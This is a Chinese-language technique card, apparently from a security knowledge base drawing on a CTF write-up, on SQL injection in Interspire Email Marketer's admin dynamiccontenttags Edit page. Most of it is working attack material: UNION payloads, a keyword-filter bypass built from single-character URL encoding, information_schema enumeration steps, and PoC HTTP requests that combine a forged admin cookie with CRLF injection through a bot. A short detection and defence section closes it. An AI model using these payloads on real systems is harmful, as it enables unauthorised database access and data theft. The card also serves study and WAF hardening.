---
id: web-generic-sqli-interspire-dynamiccontenttags-edit-id-union
title: Interspire Email Marketer 后台 dynamiccontenttags 编辑 id 参数 SQL 注入：4 列 UNION 回显在表单字段 value，用 %75nion 单字符 URL 编码绕过只查原始串的关键词过滤
type: scenario
domain: web
path: web/generic/sqli
technique: interspire-dynamiccontenttags-edit-id-union-sqli
tags:
- sqli
- mysql
- union
- php
- interspire
- url-encoding
- waf-bypass
- admin
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1441
  verified_at: '2026-12-20T21:40:20+08:00'
  notes: '已对照原文全文与图 20-26 核对：img20 POST /bot 带 id=-1%27+UNION+Select+1,2,3,4--%20- 的 url_path 返回 {"error":"Error: Filter is working!!!"}；img21 Intruder fuzz 显示 BINARY/JOIN/MATCH/MIDDLEINT/NO_WRITE_TO_BINLOG/ORDER/OUTFILE/REGEXP/STRAIGHT_JOIN/UNION/VARBINARY/WRITE/$/#/'' 命中（200/186 字节）而 FALSE/FOR/FULLTEXT/INSENSITIVE/GRANT 放行（3080 字节）；img22 id=-1%27+%75nion+select+1,<marker>,3,4--%20- 回显 value="<marker>"、字段 name="dynamiccontenttags_name"；img23 database()→emailmarketer；img24 information_schema 枚举表名（limit 73,1 出表名）；img25 0x 十六进制表名 where 得列名 s3cret；img26 select s3cret from <表名> limit 1 出目标数据。原文引用 exploit-db 37935。未验证点：未对真实 IEM 复现；回显列序（第 2 列）与 ''id=-1'' 使原查询为空为合理推断。'
url: /docs/web/generic/sqli/web-generic-sqli-interspire-dynamiccontenttags-edit-id-union/
draft: false
kb_aliases:
- Interspire Email Marketer SQL 注入
- dynamiccontenttags SQLi
- admin/index.php Page=Addons id 注入
- '%75nion 绕过关键词过滤'
- emailmarketer SQL 注入
- IEM SQLi
- Addon=dynamiccontenttags Action=Edit
---

## 一句话结论

Interspire Email Marketer 后台 `admin/index.php?Page=Addons&Addon=dynamiccontenttags&Action=Edit&id=<id>` 的 `id` 直接拼进 SQL：公有 exploit 给的是 4 列 UNION（`id=-1' UNION Select 1,2,3,4-- -`），回显点是表单字段 `dynamiccontenttags_name` 的 `value`；外层按 url_path 原始字符串拦 SQL 关键字的过滤（命中时返回 `Error: Filter is working!!!`）可以用一个字符的 URL 编码（`%75nion`）绕过——后面 Apache/PHP 解码后仍是 `union`——再用 `database()`、`information_schema` 与 `0x...` 十六进制表名即可取出库名/表名/列名/数据。

## 原理

- **注入点**：IEM 后台插件（Addons）里 Dynamic Content Tags 的编辑页（`Action=Edit`），`id` 参数未整型化/未参数化，直接进 SQL；`id=-1'` 使原查询为空，UNION 的第二行渲染进页面。
- **列数与回显**：exploit-db 37935 公开的 payload 即 4 列 `id=-1' UNION Select 1,2,3,4-- -`（原文未再测列数）；第 2 列回显在 "Dynamic Content Tag Name" 输入框，即 HTML 的 `... name="dynamiccontenttags_name" ... class="Field250 form_text" value="<回显>"`。
- **认证门槛**：该页在 admin 后台，需要管理员登录态；原文用伪造的 `IEM_CookieLogin` 进后台（见关联卡），再经 URL 请求 bot 的 CRLF 注入把 Cookie 带进只能本机访问的 8088（见关联卡）。
- **关键词过滤与编码绕过**：外层（bot）对 `url_path` 原始字符串做黑名单——`UNION`、`JOIN`、`OUTFILE`、`REGEXP`、`BINARY`、`ORDER`、`WRITE`、`$`、`#`、`'` 等命中即返回 `Error: Filter is working!!!`（200/186 字节），而 `FALSE`、`FOR`、`FULLTEXT`、`INSENSITIVE`、`GRANT` 等放行（3080 字节）；但后端（Apache/PHP）会对 URL 做一次解码，于是把关键字的某个字母写成 `%XX`（`%75nion`=union、`%73elect`=select、`%54ABLE_NAME`、`%66rom`、`%73chema`、`%63oncat`、`%630LUMNS`、`%77here`）即可让黑名单看不到完整关键字，到 PHP 侧已是解码后的 SQL。
- `information_schema` 的表/列名用 `0x` 十六进制表名（如 `TABLE_NAME=0x<表名hex>`）替代引号，同样绕引号过滤。

## 触发条件

- 目标为 Interspire Email Marketer（带 Addons → Dynamic Content Tags 插件/功能）；
- 能访问后台 `admin/index.php` 的 `Page=Addons&Addon=dynamiccontenttags&Action=Edit`（需管理员 Cookie，如 `IEM_CookieLogin` 伪造）；
- 前方若有 SQL 关键词过滤，只作用于未解码的 url_path（可用单字符 URL 编码绕过）。

## 利用步骤

1. 拿到管理员 Cookie 并进入后台（见关联卡：`IEM_CookieLogin` 伪造 + `url_path` CRLF 注入）。
2. 确认注入：`admin/index.php?Page=Addons&Addon=dynamiccontenttags&Action=Edit&id=-1' UNION Select 1,2,3,4-- -`（若被过滤返回 `Error: Filter is working!!!`，改用编码版本）。
3. 编码绕过：把 `union` 写成 `%75nion`，`select` 可写 `select` 或 `%73elect`，空格用 `+`；回显验证 `id=-1%27+%75nion+select+1,'marker',3,4--%20-` → 页面 `dynamiccontenttags_name` 的 `value="marker"`。
4. 取库名：`id=-1%27+%75nion+select+1,database(),3,4--%20-` → `emailmarketer`。
5. 取表名：`id=-1%27+%75nion+select+1,((select+%54ABLE_NAME+%66rom+information_%73chema.%54ABLES+%77here+%54ABLE_%53CHEMA=database()+limit+N,1)),3,4--%20-`（改 `limit N,1` 枚举）。
6. 取列名：`...(select+group_%63oncat(COLUMN_NAME)+%66rom+information_%73chema.%630LUMNS+where+%54ABLE_NAME=0x<表名hex>)...` → `s3cret`（原文所得列名）。
7. 取数据：`...(select+s3cret+%66rom+<表名>+limit+1)...` → flag。

## PoC

```http
POST /bot HTTP/1.1
Host: <bot-host>:1337
Content-Type: application/json
X-Requested-With: XMLHttpRequest

{"url_path":"admin/index.php?Page=Addons&Addon=dynamiccontenttags&Action=Edit&id=-1%27+%75nion+select+1,(select+s3cret+%66rom+<表名>+limit+1),3,4--%20- HTTP/1.1\r\nCookie: IEM_CookieLogin=<...>\r\n","host":"127.0.0.1:8088"}
```

直接对 IEM 发送时（不需 bot 包裹）：

```text
GET /admin/index.php?Page=Addons&Addon=dynamiccontenttags&Action=Edit&id=-1%27+%75nion+select+1,database(),3,4--%20- HTTP/1.1
Host: <iem-host>
Cookie: IEM_CookieLogin=<...>
```

## 变体与关联

- 认证 Cookie 来源（IEM 认证绕过）：[[web-generic-auth-cookie-interspire-iem-cookielogin-admin-bypass]]；经 bot 的 `url_path` CRLF 注入把 Cookie 带进本机 admin：[[web-generic-crlf-url-path-request-line-cookie-header-injection]]。
- `%XX` 单字符编码绕过 WAF 字面匹配 / 解码差异类卡：[[web-generic-sqli-yunsuo-versioned-comment-time-blind-bypass]]（`%53elect` 藏 select）、[[web-generic-sqli-yunsuo-versioned-comment-nested-keyword-split-bypass]]、[[web-generic-sqli-applecms-wd-double-encode-chksql-bypass]]、[[web-generic-sqli-escape-before-urldecode-second-order-encoding]]。
- 各类后台 UNION 回显注入可参照 `web/generic/sqli` 下同族产品卡（如 [[web-generic-sqli-bluecms-adjs-ad-id-union-injection]]）。

## 检测与防御

- 检测：后台 `Action=Edit&id=` 请求中出现 `%75nion`/`%73elect`/`information_%73chema` 等混合编码关键字、`--%20-` 注释；同一后台会话对 id 参数反复请求（按 limit 逐行枚举）；bot 层的关键词拦截日志。
- 防御：SQL 参数化 / 整型化（`intval`）；WAF 应在解码后的规范 URL 上匹配关键字而不是只看原始串；及时升级或下线该产品；后台限 IP 访问。
